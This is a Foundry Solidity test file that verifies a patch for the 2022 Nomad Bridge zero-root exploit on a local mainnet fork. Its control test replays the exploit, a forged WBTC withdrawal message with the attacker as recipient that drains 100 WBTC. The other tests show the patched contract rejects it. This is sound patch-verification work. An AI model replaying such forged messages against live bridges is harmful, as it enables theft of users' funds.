// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";

// Patch verification for the Nomad Bridge zero-root drain (Aug 2022).
//
// The fix (patch/fix.diff) is Nomad's own commit 0e02cc1 (monorepo PR #441, "fix: zero
// root is not acceptableRoot"): acceptableRoot() returns false for LEGACY_STATUS_NONE
// (bytes32(0)), and initialize() only pre-approves a non-zero committed root. The patched
// runtime in patch/runtime/<address>.hex is the patched Replica source compiled with the
// on-chain contract's exact settings (solc 0.7.6), immutables carried over; it is built by
// crypto-training's scripts/build-poc-patch.mjs and is the same code the EVM Playground
// runs in "Patched" mode. The Replica proxy delegatecalls into that logic address.
//
// Run offline: _shared/run_poc.sh 2022-08-NomadBridge_exp --match-path test/NomadBridge_patch.sol -vv

interface IReplicaPatchView {
    function process(bytes memory _message) external returns (bool _success);
    function prove(bytes32 _leaf, bytes32[32] calldata _proof, uint256 _index) external returns (bool);
    function acceptableRoot(bytes32 _root) external view returns (bool);
    function confirmAt(bytes32 _root) external view returns (uint256);
    function messages(bytes32 _leaf) external view returns (bytes32);
    function setConfirmation(bytes32 _root, uint256 _confirmAt) external;
    function owner() external view returns (address);
}

interface IERC20Balance {
    function balanceOf(address) external view returns (uint256);
}

contract NomadBridgePatchTest is Test {
    IReplicaPatchView constant REPLICA = IReplicaPatchView(0x5D94309E5a0090b165FA4181519701637B6DAEBA); // proxy
    address constant REPLICA_LOGIC = 0xB92336759618F55bd0F8313bd843604592E27bd8; // vulnerable logic
    address constant BRIDGE_ROUTER = 0x88A69B4E698A4B090DF6CF5Bd7B2D47325Ad30A3;
    IERC20Balance constant WBTC = IERC20Balance(0x2260FAC5E5542a773Aa44fBCfeDf7C193bc2C599);
    uint256 constant AMOUNT = 100e8; // 100 WBTC, the amount in the copied message
    string constant PATCHED_RUNTIME = "patch/runtime/0xb92336759618f55bd0f8313bd843604592e27bd8.hex";

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8545", 15_259_100);
        vm.label(address(REPLICA), "Replica (proxy)");
        vm.label(REPLICA_LOGIC, "Replica (logic)");
        vm.label(BRIDGE_ROUTER, "BridgeRouter");
        vm.label(address(WBTC), "WBTC");
    }

    function _applyPatch() internal {
        vm.etch(REPLICA_LOGIC, vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    /// The message from test/NomadBridge_exp.sol: a real beam->eth WBTC withdrawal
    /// (nonce 0x13d6) with only the recipient replaced.
    function _message(address recipient) internal pure returns (bytes memory) {
        bytes memory msgP1 =
            hex"6265616d000000000000000000000000d3dfd3ede74e0dcebc1aa685e151332857efce2d000013d60065746800000000000000000000000088a69b4e698a4b090df6cf5bd7b2d47325ad30a3006574680000000000000000000000002260fac5e5542a773aa44fbcfedf7c193bc2c59903000000000000000000000000";
        bytes memory msgP2 =
            hex"00000000000000000000000000000000000000000000000000000002540be400e6e85ded018819209cfb948d074cb65de145734b5b0852e4a5db25cac2b8c39a";
        return bytes.concat(msgP1, abi.encodePacked(recipient), msgP2);
    }

    /// Control: on the original logic the never-proven message is processed and the
    /// bridge pays out 100 WBTC.
    function test_vulnerable_forgedMessageDrainsBridge() public {
        bytes memory m = _message(address(this));
        assertEq(REPLICA.messages(keccak256(m)), bytes32(0), "message was never proven");
        assertEq(REPLICA.confirmAt(bytes32(0)), 1, "bad initialization: zero root pre-approved");
        uint256 bridgeBefore = WBTC.balanceOf(BRIDGE_ROUTER);

        assertTrue(REPLICA.process(m));

        emit log_named_decimal_uint("vulnerable: attacker WBTC", WBTC.balanceOf(address(this)), 8);
        emit log_named_decimal_uint("vulnerable: bridge WBTC lost", bridgeBefore - WBTC.balanceOf(BRIDGE_ROUTER), 8);
        assertEq(WBTC.balanceOf(address(this)), AMOUNT, "attacker received 100 WBTC");
        assertEq(bridgeBefore - WBTC.balanceOf(BRIDGE_ROUTER), AMOUNT, "bridge lost 100 WBTC");
    }

    /// Patched: the same call reverts with "!proven"; the bridge keeps its WBTC even though
    /// confirmAt[0x00..0] is still 1 in storage.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        bytes memory m = _message(address(this));
        assertEq(REPLICA.confirmAt(bytes32(0)), 1, "state unchanged: zero root still has confirmAt = 1");
        assertFalse(REPLICA.acceptableRoot(bytes32(0)), "zero root no longer acceptable");
        uint256 bridgeBefore = WBTC.balanceOf(BRIDGE_ROUTER);

        vm.expectRevert(bytes("!proven"));
        REPLICA.process(m);

        emit log_named_decimal_uint("patched: attacker WBTC", WBTC.balanceOf(address(this)), 8);
        emit log_named_decimal_uint("patched: bridge WBTC", WBTC.balanceOf(BRIDGE_ROUTER), 8);
        assertEq(WBTC.balanceOf(address(this)), 0, "attacker received nothing");
        assertEq(WBTC.balanceOf(BRIDGE_ROUTER), bridgeBefore, "bridge keeps its WBTC");
        assertEq(REPLICA.messages(keccak256(m)), bytes32(0), "message not marked processed");
    }

    /// Patched: a message that IS proven against a confirmed root is still delivered.
    /// The root is the Merkle root of a one-leaf tree (index 0, zero siblings); governance
    /// confirms it with setConfirmation(), the relayer proves the leaf and processes it.
    function test_patched_provenMessageStillProcessed() public {
        _applyPatch();
        address bob = makeAddr("bob");
        bytes memory m = _message(bob);
        bytes32 leaf = keccak256(m);

        bytes32[32] memory proof; // all-zero siblings
        bytes32 root = leaf;
        for (uint256 i = 0; i < 32; i++) {
            root = keccak256(abi.encodePacked(root, proof[i])); // index 0: leaf is always the left node
        }

        // Before the root is confirmed, the leaf cannot be proven or processed.
        assertFalse(REPLICA.prove(leaf, proof, 0), "unconfirmed root rejected");
        vm.expectRevert(bytes("!proven"));
        REPLICA.process(m);

        vm.prank(REPLICA.owner());
        REPLICA.setConfirmation(root, block.timestamp);
        assertTrue(REPLICA.acceptableRoot(root), "confirmed root acceptable");

        assertTrue(REPLICA.prove(leaf, proof, 0), "leaf proven against the confirmed root");
        assertEq(REPLICA.messages(leaf), root, "message status = its proven root");

        uint256 bridgeBefore = WBTC.balanceOf(BRIDGE_ROUTER);
        assertTrue(REPLICA.process(m));
        emit log_named_decimal_uint("patched: bob WBTC after proven message", WBTC.balanceOf(bob), 8);
        assertEq(WBTC.balanceOf(bob), AMOUNT, "recipient paid");
        assertEq(bridgeBefore - WBTC.balanceOf(BRIDGE_ROUTER), AMOUNT, "bridge paid exactly the amount");
        assertEq(REPLICA.messages(leaf), bytes32(uint256(2)), "marked processed");

        // Replay of the same message is rejected.
        vm.expectRevert(bytes("!proven"));
        REPLICA.process(m);
    }
}
